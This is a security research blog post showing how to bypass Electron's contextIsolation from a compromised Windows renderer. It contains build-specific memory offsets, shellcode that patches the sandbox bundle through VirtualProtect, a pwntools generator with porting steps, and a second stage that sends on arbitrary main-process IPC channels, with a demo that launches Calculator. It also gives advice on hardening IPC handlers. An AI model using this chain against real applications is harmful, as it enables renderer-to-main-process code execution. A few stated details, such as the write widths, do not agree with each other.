---
layout: post
title: "Bypassing Electron contextIsolation from a compromised renderer"
date: 2026-12-21 10:00:00 +0000
categories: [browser-exploitation, electron]
tags: [electron, v8, contextisolation, renderer, ipc, exploitation, windows]
description: "Locating Electron's isolated world in renderer memory and executing arbitrary JavaScript in the preload context, starting from an already compromised renderer."
image: /v8_blog/blog2_files/preview-electron.png
---

## Introduction

If an attacker can run native code in an Electron renderer, `contextIsolation` stops protecting anything. This post shows how to find Electron’s isolated JavaScript context in the renderer’s memory and use it to run arbitrary JavaScript in the preload context. That bypasses the separation `contextIsolation` is meant to enforce.

In this post, *preload context* means the isolated world: the context where a preload script would run. The app does not need a preload script. The technique works against a plain renderer with `contextIsolation` and `sandbox` enabled and no preload configured. No preload file is modified either. What gets patched is Electron’s own internal renderer bundle, in memory.

`contextIsolation` separates JavaScript contexts. It does not separate processes. The page’s main world and the isolated world where Electron’s internals (and preload scripts, if any) run share one renderer process, one address space and one V8 isolate. So memory corruption in the renderer can reach the privileged context without crossing any OS-level boundary.

The post covers:

- How the isolated world is represented in renderer process memory, and how to find it.
- How to get from that structure to executing arbitrary JavaScript in the preload context.
- What this gives an attacker, and what the main process can do to limit the impact.

## Scope and threat model

This research starts after the renderer has already been compromised. It assumes the attacker can already execute native code in the renderer process. How to get there is covered in my previous post, [*From V8 Sandbox Escape to Renderer Code Execution*](https://p3rr0x.github.io/browser-exploitation/v8/2026/12/21/v8-sandbox-escape-to-renderer-code-execution.html), and is not repeated here: no V8 or Blink bug and no initial memory-corruption primitive is discussed in this post.

**Assumed attacker capabilities**

- Native code execution, or an equivalent read/write primitive, inside an Electron renderer process.
- Control limited to the page’s main world. The attacker has no direct handle on the isolated world.

**Target configuration**

- `contextIsolation: true`, the default since Electron 12.
- `nodeIntegration: false`.
- `sandbox: true` on the renderer, which is also the default since Electron 20. The preload context therefore has the sandboxed module subset, not full Node.js.
- No preload script required. Electron runs its internal sandbox bundle in the isolated world of every sandboxed renderer, whether or not the app configures a preload.

**Test environment**

| Component | Version |
| --- | --- |
| Electron | 36.9.5 |
| Chromium | 136.0.7103.177 |
| V8 | 13.6 (shipped with Chromium 136) |

The renderer reports this user agent:

```
Chrome/136.0.7103.177 Electron/36.9.5
```

The memory layouts and offsets described in this post are specific to this build. Other Electron, Chromium or V8 versions will most likely need them re-derived.

**Out of scope**

- Getting initial code execution in the renderer.
- Escaping the Chromium sandbox into the main process or the OS, other than through capabilities the preload context already legitimately has.

## Background: contextIsolation, isolated worlds and the preload context

Electron’s `contextIsolation` is built on Blink’s *isolated worlds*, the mechanism Chrome extensions use for content scripts. With it enabled, each frame has at least two JavaScript worlds:

| World | Who runs there | Blink world ID |
| --- | --- | --- |
| Main world | The page’s own scripts (untrusted content) | 0 |
| Isolated world | Electron’s renderer internals, and the app’s preload script if it has one | 999 (`WorldIDs::ISOLATED_WORLD_ID` in Electron) |

Each world gets its own `v8::Context`, which means its own global object, its own built-ins and prototypes, and its own JS wrappers for shared DOM objects. Because of this, the page can’t tamper with `Array.prototype`, `Function.prototype.call` or other built-ins the preload relies on, and it gets no reference to anything the preload hasn’t explicitly exported.

The only sanctioned channel between the two worlds is `contextBridge.exposeInMainWorld()`. Values passed across it are copied or proxied, never shared by reference.

What the preload context can do depends on `sandbox`, which defaults to `true` for renderers since Electron 20:

- **Sandboxed:** the preload has a polyfilled `require` that exposes a limited subset of modules, including `ipcRenderer`, `contextBridge`, `webFrame` and `events`. Running code here gives the attacker unrestricted access to every IPC channel the main process handles.
- **Not sandboxed:** the preload has full Node.js. Running code here is equivalent to executing arbitrary commands with the user’s privileges.

The key point for this research: both worlds live in the same V8 isolate and the same process. The isolation is a JavaScript-level invariant that the engine enforces, not a memory boundary. An attacker with read/write over the renderer’s memory is not bound by that invariant.

## Locating the isolated context in process memory

### Step 1: the embedded `sandbox_bundle` source

Electron’s renderer-side JavaScript is not shipped as files on disk. At build time, `js2c` compiles it into the binary as static data. A sandboxed renderer runs the bundle registered as `electron/js2c/sandbox_bundle`, and that bundle’s source text sits in the read-only data of `electron.exe`.

Because the source is part of the image, its RVA (its offset from the `electron.exe` image base) is the same in every renderer process of a given build. ASLR changes the base address, but not the offset. That makes the bundle source a stable anchor for the rest of the search.

To find it, start Electron so that it opens a renderer:

```bat
C:\Users\p3rr0\Desktop\electron36>electron.exe --js-flags="--allow-natives-syntax" resources/main.js
```

`--allow-natives-syntax` turns on V8’s `%`-prefixed runtime functions, such as `%SystemBreak()`, which help when inspecting objects during research.

Attach WinDbg to the renderer process and search the `electron` image for the bundle’s file name as an ASCII string:

```
s -a electron L?0x10000000 "sandbox_bundle.js"
```

`L?` lifts WinDbg’s default limit on the size of the search range, so all 0x10000000 bytes starting at the module base are scanned.

The search returns exactly one hit. That hit is not the start of the source text. It falls inside the webpack license banner that opens the bundle:

```
/*! For license information please see sandbox_bundle.js.LICENSE.txt */
```

The banner prefix ` /*! For license information please see  ` is 39 bytes long (0x27), so the bundle source starts 0x27 bytes before the hit:

```
0:032> s -a electron L?0x10000000 "sandbox_bundle.js"
00007ff6`958e5b17  73 61 6e 64 62 6f 78 5f-62 75 6e 64 6c 65 2e 6a  sandbox_bundle.j

0:032> dc 00007ff6`958e5b17 - 0x27
00007ff6`958e5af0  20212a2f 20726f46 6563696c 2065736e  /*! For license
00007ff6`958e5b00  6f666e69 74616d72 206e6f69 61656c70  information plea
00007ff6`958e5b10  73206573 73206565 62646e61 625f786f  se see sandbox_b
00007ff6`958e5b20  6c646e75 736a2e65 43494c2e 45534e45  undle.js.LICENSE
00007ff6`958e5b30  7478742e 0a2f2a20 7b797274 636e7566  .txt */.try{func
00007ff6`958e5b40  6e6f6974 5f5f5f20 63656c65 6e6f7274  tion ___electron
00007ff6`958e5b50  6265775f 6b636170 696e695f 285f5f74  _webpack_init__(
00007ff6`958e5b60  28287b29 7b3e3d29 20726176 227b3d65  ){(()=>{var e={"

0:032> ? 00007ff6`958e5af0 - electron
Evaluate expression: 166746864 = 00000000`09f05af0
```

The address we keep is ``00007ff6`958e5af0``, the first byte of the `sandbox_bundle` source. The bundle body (`try{function ___electron_webpack_init__(){...`) follows the banner directly, and webpack’s module map (`./node_modules/base64-js/index.js`, ...) comes after it.

Subtracting the module base (`electron`) gives the bundle’s offset inside the image:

| Value | Address / offset |
| --- | --- |
| `sandbox_bundle` source (this run) | ``00007ff6`958e5af0`` |
| `electron.exe` image base (this run) | ``00007ff6`8b9e0000`` |
| RVA of the source (constant for Electron 36.9.5, x64) | `0x9f05af0` (166746864) |

The base comes out 64 KB aligned, as Windows image bases are, which confirms the subtraction. In any renderer of this build, the bundle source is at `image_base + 0x9f05af0`. An attacker who already has a code pointer into `electron.exe` can work out the address with no memory scan at all.

### Step 2: the V8 flag that controls how the bundle is loaded

Rewriting the bundle source in memory is not enough. With the default V8 flags, Electron does not compile the bundle again from the modified text. It loads the cached version, so the modification never runs. Before touching the bundle, we need the location of the flag that controls this behavior.

V8 keeps all of its runtime flags in one global structure, `v8::internal::v8_flags` (type `v8::internal::FlagValues`).

The flag that matters here is `compilation_cache`, which controls whether V8 reuses already compiled code instead of compiling from source again.

The WinDbg commands below resolve symbols, so the debugger needs Electron’s PDBs. Electron publishes them on its symbol server, `https://symbols.electronjs.org`.

First, resolve the address of `v8_flags`:

```
0:032> x electron!v8::internal::v8_flags
00007ff6`974c8000 electron!v8::internal::v8_flags = struct v8::internal::FlagValues
```

Then convert it to an offset from the image base:

```
0:032> ? 00007ff6`974c8000 - electron
Evaluate expression: 195985408 = 00000000`0bae8000
```

That implies an image base of ``00007ff6`8b9e0000``, the same value found in Step 1. The structure starts on a page boundary (`…8000`): V8 page-aligns `v8_flags` so that the flags page can be made read-only when flags are frozen.

Next, dump the structure layout to get each flag’s offset. `dt` prints every V8 flag, so the output is long:

```
0:032> dt electron!v8::internal::v8_flags
   +0x000 experimental     : v8::internal::FlagValue<bool>
   +0x001 abort_on_contradictory_flags : v8::internal::FlagValue<bool>
   +0x002 exit_on_contradictory_flags : v8::internal::FlagValue<bool>
   +0x003 allow_overwriting_for_next_flag : v8::internal::FlagValue<bool>
   +0x004 use_strict       : v8::internal::FlagValue<bool>
   +0x005 trace_temporal   : v8::internal::FlagValue<bool>
   +0x006 harmony          : v8::internal::FlagValue<bool>
   ...
   +0x535 compilation_cache : v8::internal::FlagValue<bool>
   ...
```

Search the output for `compilation_cache` and write down its offset. Each `FlagValue<bool>` takes one byte.

| Symbol | Offset in `v8_flags` | RVA from `electron.exe` base | Address (this run) |
| --- | --- | --- | --- |
| `v8::internal::v8_flags` | `0x000` | `0xbae8000` | ``00007ff6`974c8000`` |
| `compilation_cache` | `0x535` | `0xbae8535` | ``00007ff6`974c8535`` |

All of these offsets are fixed for Electron 36.9.5 x64, just like the bundle’s RVA. A compromised renderer can therefore compute every address it needs from the image base alone, without symbols and without scanning memory.

### Step 3: the cached flag hash

Changing the flag still is not enough. V8 does not compare cached code against the flag values themselves. It compares it against a hash of them, and that hash is computed once and then cached.

In V8 13.6, the logic in `src/flags/flags.cc` reduces to this (simplified):

```cpp
FlagValues v8_flags PERMISSION_MUTABLE_SECTION;   // page-aligned, see Step 2
static std::atomic<uint32_t> flag_hash{0};

uint32_t FlagList::Hash() {
  if (uint32_t hash = flag_hash.load(std::memory_order_relaxed)) return hash;
  uint32_t hash = ComputeFlagListHash();   // hash of the current flag values, | 1 so never 0
  flag_hash.store(hash, std::memory_order_relaxed);
  return hash;
}
```

The code cache uses this hash. `SerializedCodeData` (`src/snapshot/code-serializer.cc`) stores `FlagList::Hash()` in the cache header at `kFlagHashOffset` when the cache is created. When the cache is consumed, `SanityCheckWithoutSource()` compares the stored value with the current `FlagList::Hash()`:

- **Hashes match:** the cached code is accepted and the original bundle runs, whatever the source in memory now says.
- **Hashes differ:** the check returns `kFlagsMismatch`, the cached data is rejected, and V8 compiles the script from source.

After startup, `flag_hash` already holds the hash of the original flags. Changing `compilation_cache` does not update it: `Hash()` keeps returning the cached value, the code cache still matches, and the patched bundle never runs.

The fix is in `Hash()` itself: `0` is reserved to mean “not computed yet”. Writing `0` to `flag_hash` makes the next `Hash()` call recompute the hash from the modified flags. The new value no longer matches the one in the code cache header, so the cache is rejected and the bundle is compiled from the patched source. The current value of the hash doesn’t matter. Only its address does.

Resolve `flag_hash` the same way as `v8_flags`:

```
0:032> x electron!v8::internal::flag_hash
00007ff6`97590ee8 electron!v8::internal::flag_hash = struct std::__Cr::atomic<unsigned int>
0:032> dq 00007ff6`97590ee8 L1
00007ff6`97590ee8  00000000`0c9031df
0:032> ? 00007ff6`97590ee8 - electron
Evaluate expression: 196808424 = 00000000`0bbb0ee8
```

`flag_hash` is a 32-bit `std::atomic<unsigned int>`, so only the low four bytes of the `dq` output are the hash: `0x0c9031df`. The lowest bit is set, as the `| 1` in `ComputeFlagListHash()` requires. Clearing it takes a 4-byte write. An 8-byte write would also overwrite whatever comes after the variable.

### Summary of offsets (Electron 36.9.5, x64)

| Target | Type | RVA from `electron.exe` base | Address (this run) |
| --- | --- | --- | --- |
| `sandbox_bundle` source | `char[]` | `0x9f05af0` | ``00007ff6`958e5af0`` |
| `v8_flags.compilation_cache` | `FlagValue<bool>`, 1 byte | `0xbae8535` | ``00007ff6`974c8535`` |
| `flag_hash` | `std::atomic<uint32_t>`, 4 bytes | `0xbbb0ee8` | ``00007ff6`97590ee8`` |

The image base in this run was ``00007ff6`8b9e0000``.

## Executing arbitrary JavaScript in the preload context

The last step is to patch the bundle source itself, using the shellcode already running in the renderer. Writing a lot of JavaScript into the isolated bundle from shellcode means a lot of tedious work. The shellcode gets too long, any syntax error breaks the whole bundle, and the more JavaScript you write, the more offsets you have to calculate. Instead, the patch reuses only the bytes of the license comment at the start of the bundle, and uses them for a small stub that hands off to a second-stage script.

### Why the start of the bundle

Electron does not run `sandbox_bundle` as a plain script. It compiles the bundle as the body of a function with a single parameter, `binding`, and calls it with an object populated by `InitializeBindings()`. In `electron_sandboxed_renderer_client.cc`:

```cpp
// Wrap the bundle into a function that receives the binding object as
// argument.
auto binding = v8::Object::New(isolate);
InitializeBindings(binding, isolate, context, render_frame);

std::vector<v8::Local<v8::String>> sandbox_preload_bundle_params = {
    node::FIXED_ONE_BYTE_STRING(isolate, "binding")};
```

This has two consequences for the patch:

1. **It runs in the isolated world.** With `contextIsolation` enabled, the bundle runs in the isolated world’s context, the same world where a preload script would run.
2. **It runs before anything else.** The first bytes of the source execute before the bundle sets up the preload environment, and `binding` is already in scope as a function parameter.

### The stub

The stub does two things:

1. **Exposes `binding` as a global** of the isolated world. `binding` is only a local parameter of the wrapper function, so it disappears once the bundle returns. Assigning it to a global property keeps it reachable from any code that later runs in the isolated world.
2. **Loads a second-stage JavaScript file.** That file is loaded from the isolated world, so it sees the global from step 1 and gets the full `binding` object without having to fit inside the patch.

### Size constraint

The stub has to fit in the bytes the comment already uses. The bundle source is a fixed-length string inside the image, so the patch can overwrite bytes but cannot insert any. From the Step 1 dump:

| Range | Content | Size |
| --- | --- | --- |
| `…5af0`–`…5b36` | `/*! For license information please see sandbox_bundle.js.LICENSE.txt */` | 71 bytes (`0x47`) |
| `…5b37` | `\n` | 1 byte |
| `…5b38` | `try{function ___electron_webpack_init__(){...` | start of the real bundle |

That leaves 72 bytes (`0x48`), newline included, for the stub. Any bytes the stub doesn’t use must still form valid JavaScript before `try{`, for example spaces or a shortened comment.

### The patch string

This is the whole patch written over the license comment:

```js
*/window.zz=binding;import(`${location.origin}/asd.js`);/*
```

It is 58 bytes. Rather than replacing the comment, it is written right after the comment opener `/*`, so it reuses the comment’s own delimiters:

- The patch’s leading `*/` closes the original `/*` comment.
- The patch’s trailing `/*` opens a new comment, and the original `  */ ` at the end of the banner closes it.

Nothing after the patch needs padding, and the bundle code from `try{` onward is untouched. The bundle source starts 0x27 bytes before the `sandbox_bundle.js` search hit, so the write starts 0x25 bytes before the hit (``00007ff6`958e5b17 - 0x25 = 00007ff6`958e5af2``), just after the `/*`. The first 71 bytes of the bundle become:

```js
/**/window.zz=binding;import(`${location.origin}/asd.js`);/*ENSE.txt */
```

That is 2 + 58 + 11 = 71 bytes, exactly the size of the original banner. The `!` of `/*!` is overwritten, which leaves an empty `/**/` comment, and the leftover `ENSE.txt` ends up inside the new comment.

Each statement:

| Code | Effect |
| --- | --- |
| `window.zz=binding;` | Stores the `binding` object in a global of the isolated world. This code runs in the isolated world, so `window` is that world’s global, and `zz` is visible to all isolated-world code but not to the page’s main world. |
| ``import(`${location.origin}/asd.js`);`` | Dynamically imports a second-stage module from the page’s own origin. Building the URL from `location.origin` avoids hardcoding a host and keeps the patch short. The module is evaluated in the isolated world, so it can read `window.zz`. |

`import()` is asynchronous. The bundle keeps running and finishes setting up the preload environment as usual, and `asd.js` runs afterwards with `binding` reachable through `window.zz`.

### The second stage: `asd.js`

`asd.js` is an ordinary JavaScript module served from the page’s origin. It can contain any code we want to run in the isolated world, and it reaches Electron’s raw `binding` object through the global `zz`. Its size isn’t limited by the patch, and changing it needs no new memory writes.

This matters because whatever the app exposes through `contextBridge` (if it has a preload at all) no longer limits what the attacker can do. `binding` is the object Electron’s sandbox bundle uses to build `ipcRenderer` itself, so the second stage can open its own IPC channel to the main process and send on any channel name, not just the ones a preload exposes.

The demo app’s main process has an IPC listener that runs commands on demand. This `asd.js` reaches it:

```js
// zz == binding
console.log(zz.process.argv);

let ipc1 = zz.get('electron_renderer_ipc').createForRenderFrame();
ipc1.send(false, 'run-command', ['calc']);
```

| Line | Effect |
| --- | --- |
| `zz.process.argv` | Reads the renderer’s command line from the `process` object Electron puts on `binding`, as proof of access to the binding. |
| `zz.get('electron_renderer_ipc')` | Fetches Electron’s internal IPC binding, the same one the sandbox bundle wraps to build `ipcRenderer`. |
| `.createForRenderFrame()` | Creates an IPC endpoint bound to the current frame, so messages reach the main process exactly as if Electron’s own ipcRenderer in that frame had sent them. |
| `ipc1.send(false, 'run-command', ['calc'])` | Sends `['calc']` on the `run-command` channel. The first argument, `false`, selects a regular (non-internal) channel, the same kind `ipcRenderer.send()` uses. |

`run-command` is a fictional channel used only for this demonstration. It is not part of Electron. In a real application, the reachable surface is every `ipcMain.on` / `ipcMain.handle` channel the main process registers, whether or not any preload exposes it.

### Putting it together

Patching memory does not run anything by itself. The bundle that already ran when the current page loaded is done, so the patched source only executes when Electron runs the bundle again, which happens when a new document gets its isolated world.

The full sequence, with every address relative to the `electron.exe` base:

| # | Done from | Write / action | Target (RVA) | Size | Value written |
| --- | --- | --- | --- | --- | --- |
| 1 | Shellcode | `v8_flags.compilation_cache` | `0xbae8535` | 1 byte | `0x00` (false) |
| 2 | Shellcode | `flag_hash` | `0xbbb0ee8` | 4 bytes | `0x00000000` |
| 3 | Shellcode | Patch string | `0x9f05af2` (bundle + 2) | 58 bytes | ``*/window.zz=binding;import(`${location.origin}/asd.js`);/*`` |
| 4 | JavaScript (main world) | Same-origin navigation | — | — | — |

Any navigation that loads a new same-origin document in the same renderer process works:

- `history.back()` to a same-origin entry.
- Reloading the page.
- Opening a new window on the same origin.

Same-origin documents stay in the same renderer process, so the new document is created in the address space we already patched. When Electron sets up its isolated world, the bundle is looked up in the code cache. The recomputed `flag_hash` no longer matches the hash in the cache header, so the cache is rejected and the bundle is compiled from the patched source in memory. The stub runs, exposes `binding` as `zz`, and imports `asd.js`, which now runs in the isolated world with access to Electron’s internal bindings.

## Writing to read-only memory

The write sequence above skips over one obstacle: two of the three targets are not writable.

- The `v8_flags` page is made read-only once V8 freezes the flags during startup (`base::OS::SetDataReadOnly`, see Step 2). `compilation_cache` lives on that page.
- The `sandbox_bundle` source sits in the image’s read-only data. The 58-byte patch has to be written there.

`flag_hash` is the exception: it is an ordinary mutable global in writable data, so it needs no special handling. For the other two, the shellcode marks each region writable with `VirtualProtect` before writing to it.

### Reaching VirtualProtect through the IAT

`electron.exe` imports `VirtualProtect` from `kernel32.dll`, so its resolved address already sits in the module’s import address table (IAT) at a fixed RVA. The shellcode never resolves the API through `GetProcAddress` or an export walk. It forms `image_base + IAT_RVA` and calls through the slot:

```asm
mov eax, 0xBA78910        ; RVA of the VirtualProtect IAT slot
add rax, r15             ; r15 = image base
call qword ptr [rax]     ; VirtualProtect(rcx, rdx, r8, r9)
```

The image base is not hardcoded either. The exploit from the previous post stashed it in the Array Buffer backing store, and the shellcode reads it back into `r15` before computing any address:

```asm
mov r15, [rbx - 0xB0]    ; rbx = backing store, r15 = image base
```

Every target is then formed as `r15 + <fixed RVA>`, which is why the technique carries over to any build once the RVAs are recomputed.

### Unprotect, then write

The flags page comes first. `VirtualProtect` is called over `0x800` bytes at `image_base + 0xbae8000`, enough to cover `compilation_cache` at `+0xbae8535`, which is then zeroed with a single-byte store. `flag_hash` is zeroed right after, with no `VirtualProtect`, because it is already writable:

```asm
mov byte ptr [r15 + 0xbae8535], 0   ; compilation_cache = 0
mov qword ptr [r15 + 0xbbb0ee8], 0  ; flag_hash = 0
```

The `flag_hash` store is 8 bytes wide: it clears the 4-byte hash and the 4 bytes after it, which were zero in the Step 3 dump.

The bundle comes second. `VirtualProtect` is called over `0x30000` bytes at `image_base + 0x9f05af2`, the patch location (two bytes into the bundle, just after `/*`). The 58-byte string is then written as a series of 4-byte immediate stores, each immediate the little-endian encoding of four characters:

```asm
; unprotect the bundle region
mov eax, 0x9f05af2       ; patch location RVA
add rax, r15
mov rcx, rax             ; rcx = bundle patch address
mov edx, 0x30000         ; size
mov r8d, 4               ; PAGE_READWRITE
lea r9, [rsp+0x20]       ; lpflOldProtect out
mov eax, 0xBA78910       ; VirtualProtect IAT slot
add rax, r15
call qword ptr [rax]

; write the 58-byte patch, four bytes at a time
mov edi, 0x9f05af2
add rdi, r15
mov eax, 0x69772F2A      ; "*/wi"
mov [rdi], eax
mov eax, 0x776F646E      ; "ndow"
mov [rdi+0x4], eax
; ... 12 more stores ...
mov eax, 0x20202A2F      ; "/*  "
mov [rdi+0x38], eax
```

The protection value passed to both calls is `PAGE_READWRITE` (`0x04`); execute permission is not needed, since the bundle is read as source and compiled, not run as machine code.

### Surviving the write so navigation can happen

The patched bundle runs on the next navigation, so the renderer must stay alive after shellcode executes. A crash here would leave no process to perform that navigation. The shellcode is entered through a hijacked call to `Builtins_JSToWasmWrapperAsm`, so it runs inside that builtin’s call frame; before returning it repairs that frame: it neutralizes a later bounds check and restores the stack pointer, so execution returns cleanly into the renderer rather than faulting.

```asm
xor r8d, r8d
mov dword ptr [rbp-0x110], 0   ; turns a later lea rsp,[rsp+0] into a no-op
mov dword ptr [rbp-0x108], 0   ; makes a bounds compare fail, so a jl is skipped
add rsp, 0x38
add rsp, 0x68
ret
```

The exact offsets here (`rbp-0x110`, `rbp-0x108`, the stack adjustments) belong to the specific WebAssembly frame the shellcode runs in, however this same patch instructions work on different v8 / electron versions.

### Porting the shellcode

The shellcode is not a fixed byte string. It is generated from an assembly template with pwntools, and every build-specific value is a named constant at the top of `shellcode.py`:

```python
FLAGS_BASE             = 0xbae8000
compilation_cache      = FLAGS_BASE + 0x535
VPROT_IAT              = 0xBA78910          # VirtualProtect IAT slot
isolated_script_bundle = 0x9f05af0 + 0x02   # patch location, just after /*
FLAG_HASH              = 0xbbb0ee8

SC = asm(sc_patch_bundle_base)              # assemble the template string
```

These are exactly the RVAs derived in the earlier steps. The image base never appears as a literal: the exploit from the previous post stores it in the Array Buffer backing store at a fixed offset, and the shellcode reads it back from the same slot on every run (`mov r15, [rbx - 0xB0]`). Every address is then formed as `r15 + <one of these constants>`.

Porting to another Electron or V8 build is therefore a matter of recomputing those RVAs, exactly as the earlier steps show, and reassembling. Nothing else changes, the frame repair at the end (*Surviving the write*) included: its stack offsets are fixed by the `Builtins_JSToWasmWrapperAsm` frame the shellcode runs in, which is stable across V8 builds. Only the RVAs are build-specific.

## Demo

The demo is a minimal Electron 36.9.5 app with explicitly isolated `webPreferences` and an internal IPC channel in the main process. The JavaScript half of the chain is `asd.js`, the second stage imported by the patched bundle.

### Demo files

All demo files are available under /v8\_blog/blog2\_files/ and go in one folder:

| File | Role |
| --- | --- |
| [`main.js`](/v8_blog/blog2_files/main.js) | Electron main process: registers `run-command` and loads the demo page |
| [`server.py`](/v8_blog/blog2_files/server.py) | Local server on `127.0.0.1:8080` that serves the renderer-side files |
| [`electron_demo.html`](/v8_blog/blog2_files/electron_demo.html) | Page loaded by the `BrowserWindow` |
| [`electron_demo.js`](/v8_blog/blog2_files/electron_demo.js) | Renderer-side code from my previous post, [*From V8 Sandbox Escape to Renderer Code Execution*](https://p3rr0x.github.io/browser-exploitation/v8/2026/12/21/v8-sandbox-escape-to-renderer-code-execution.html). It gets native code execution in the renderer and applies the writes listed in *Putting it together*. |
| [`wasm-module-builder.js`](/v8_blog/blog2_files/wasm-module-builder.js) | WebAssembly module builder helper from the V8 project ([`test/mjsunit/wasm/wasm-module-builder.js`](https://chromium.googlesource.com/v8/v8/+/refs/heads/13.6-lkgr/test/mjsunit/wasm/wasm-module-builder.js), BSD-style license, original copyright header kept), used by `electron_demo.js` |
| [`shellcode.py`](/v8_blog/blog2_files/shellcode.py) | pwntools generator that assembles the patch shellcode from the offset variables at the top of the file. Swap those offsets to target another build. |
| [`asd.js`](/v8_blog/blog2_files/asd.js) | Second stage imported by the patched bundle |

### Electron build and symbols

All the offsets in this post belong to the official Windows x64 build of Electron 36.9.5. Download it and its debug symbols from the [v36.9.5 release](https://github.com/electron/electron/releases?q=36&expanded=true#release-v36.9.5):

| File | Contents |
| --- | --- |
| [`electron-v36.9.5-win32-x64.zip`](https://github.com/electron/electron/releases/download/v36.9.5/electron-v36.9.5-win32-x64.zip) | The Electron runtime (`electron.exe`) |
| [`electron-v36.9.5-win32-x64-pdb.zip`](https://github.com/electron/electron/releases/download/v36.9.5/electron-v36.9.5-win32-x64-pdb.zip) | Windows PDB symbols, used by WinDbg for `x` and `dt` |
| [`electron-v36.9.5-win32-x64-symbols.zip`](https://github.com/electron/electron/releases/download/v36.9.5/electron-v36.9.5-win32-x64-symbols.zip) | Breakpad symbols, used for crash-dump symbolication |

To resolve `electron!v8::internal::v8_flags` and `electron!v8::internal::flag_hash` locally, extract the PDB archive next to `electron.exe` or add its folder to the WinDbg symbol path (`.sympath+ <folder>`, then `.reload`).

### The demo app: `main.js`

```js
const { ipcMain, app, BrowserWindow } = require('electron');
const { exec } = require('node:child_process');

ipcMain.on('run-command', (event, command) => {
    exec(command);
});

function createWindow() {
    const win = new BrowserWindow({
        width: 800,
        height: 600,
        webPreferences: {
            contextIsolation: true,
            nodeIntegration: false,
            sandbox: true
        }
    });

    win.loadURL('http://127.0.0.1:8080/electron_demo.html');
}

app.whenReady().then(() => {
    createWindow();
});
```

The `BrowserWindow` sets the isolation-related `webPreferences` explicitly, matching the target configuration of this post. These are also the Electron 36 defaults, so the explicit values only make the configuration visible:

| Setting | Value |
| --- | --- |
| `contextIsolation` | `true` |
| `sandbox` | `true` |
| `nodeIntegration` | `false` |
| `preload` | none |

`run-command` stands in for an internal IPC channel: functionality the main process offers only to trusted renderer code. In a real app, a channel like this would be reached through a narrow API that a preload exposes with `contextBridge`, and `contextIsolation` is what keeps page scripts from going around that API. The demo goes one step further and exposes it to nothing at all: there is no preload and no `contextBridge` API, so under normal conditions no code in the renderer can send on that channel.

The page is loaded from `http://127.0.0.1:8080`, so the stub’s ``import(`${location.origin}/asd.js`)`` resolves to `http://127.0.0.1:8080/asd.js`. The demo includes `server.py`, a small local server that serves `electron_demo.html` and `asd.js` on that address.

### The second stage: `asd.js`

```js
/*
javascript imported in isolated world via memory corruption
Arbitrary ipc communication with main process leaking ipcRenderer
*/
//alert();
//zz == binding
console.log(zz.process.argv)
let ipc1 = zz.get('electron_renderer_ipc').createForRenderFrame();

ipc1.send(false, 'run-command', ['calc']);
```

`send()` passes its third argument as the message’s argument list, so the handler in `main.js` receives `command = 'calc'` and the main process runs `exec('calc')`. When Calculator opens, the unsandboxed main process has executed a command requested from a renderer with no preload, full `contextIsolation` and `sandbox: true`.

### Running the demo

1. Download [`electron-v36.9.5-win32-x64.zip`](https://github.com/electron/electron/releases/download/v36.9.5/electron-v36.9.5-win32-x64.zip) and extract it.
2. In the demo folder, start the local server. It listens on `127.0.0.1:8080` and serves `http://127.0.0.1:8080/electron_demo.html`, the URL `main.js` loads:

   ```bat
   python server.py
   ```
3. From `cmd`, start the app with the extracted binary:

```bat
electron.exe path\to\main.js
```

The renderer sometimes doesn’t load properly on the first start. If that happens, stop the process with `Ctrl+C` in the terminal and run the command again.

A full run looks like this:

![Full demo run in the renderer](/v8_blog/blog2_files/renderer-full-run.png)

### Triggering the chain

Once a full run lands on the renderer and the demo page is loaded:

1. Click **RUN\_SHELLCODE**. This applies the writes from *Putting it together*: `compilation_cache`, `flag_hash` and the bundle patch.
2. Click **RELOAD** or **NEW\_WIN**. Either one triggers a same-origin navigation in the same renderer process, so the patched bundle runs and imports `asd.js`.

You can confirm it worked in two places:

- **`server.py` terminal:** a `GET` request for `/asd.js`, sent by the patched bundle’s `import()`.
- **Calculator:** it opens when `asd.js` sends `calc` on the `run-command` IPC channel and the main process runs it.

A screen recording of the full run, from `RUN_SHELLCODE` to Calculator opening:

<video controls playsinline width="100%" src="/v8_blog/blog2_files/video1.mp4">
  <a href="/v8_blog/blog2_files/video1.mp4">Download the demo recording (video1.mp4)</a>
</video>

## Conclusion

This post shows a systematic way to bypass `contextIsolation` from a compromised renderer. Starting from native code execution, three small memory writes and one same-origin navigation are enough to run arbitrary JavaScript in the isolated world, with direct access to Electron’s internal `binding` object and every IPC channel the main process registers. It works against a renderer with `contextIsolation: true`, `sandbox: true`, `nodeIntegration: false` and no preload script.

**The result: a fully isolated renderer is not isolated from the main process’s IPC surface.** A renderer with every isolation setting enabled (`contextIsolation: true`, `sandbox: true`, `nodeIntegration: false`, no preload) can still:

1. Reach Electron’s internal `binding` object in the isolated world.
2. Use everything a sandboxed preload would have access to, the module subset described in *Background*, including the raw renderer IPC binding.
3. Send messages on **any** IPC channel the main process registers, whether or not any preload or `contextBridge` API exposes it.

That last point is what matters in practice. Developers commonly treat `contextIsolation` and the sandbox as the boundary that keeps untrusted page code away from their IPC handlers. Handlers meant only for trusted preload code are therefore often less hardened: they trust their arguments, skip validation, or perform privileged operations directly. With this bypass, every one of them is reachable from a compromised renderer. An attacker only needs to find one vulnerable handler to turn renderer code execution into code execution in the unsandboxed main process, which is effectively a sandbox escape.

**Limiting the impact.** From the application’s side, nothing prevents the bypass itself. It follows from how Electron and V8 are built: the main world and the isolated world share one process, one address space and one V8 isolate. The only place to limit the impact is the main process, in the IPC handlers:

- **Check who is sending.** Verify every message comes from a trusted renderer, for example with `event.sender.id` or the origin and URL of `event.senderFrame`, and keep untrusted content in renderers that never reach sensitive handlers. This only separates one renderer from another. It cannot tell the isolated world from the page’s main world inside the same frame, so a compromised trusted renderer still passes the check.
- **Treat every IPC message as untrusted input.** Validate arguments, and don’t expose privileged operations such as running commands, writing files or opening URLs through handlers that assume only trusted code can call them.

The offsets, addresses and values in this post and in the demo are specific to the Electron 36.9.5 Windows x64 build. The method is not. Every value is derived step by step, and nothing depends on a hardcoded address:

| Value | How it is obtained |
| --- | --- |
| `electron.exe` image base | From the running process. Every other target is an offset from it. |
| `sandbox_bundle` source | Searching the image for `sandbox_bundle.js`, then stepping back to the start of the license banner. |
| `v8_flags.compilation_cache` | Resolving `v8::internal::v8_flags` with the build’s symbols, plus the field offset from `dt`. |
| `flag_hash` | Resolving `v8::internal::flag_hash` with the build’s symbols. |
| Patch location | Two bytes into the bundle, just after the banner’s opening `/*`. |

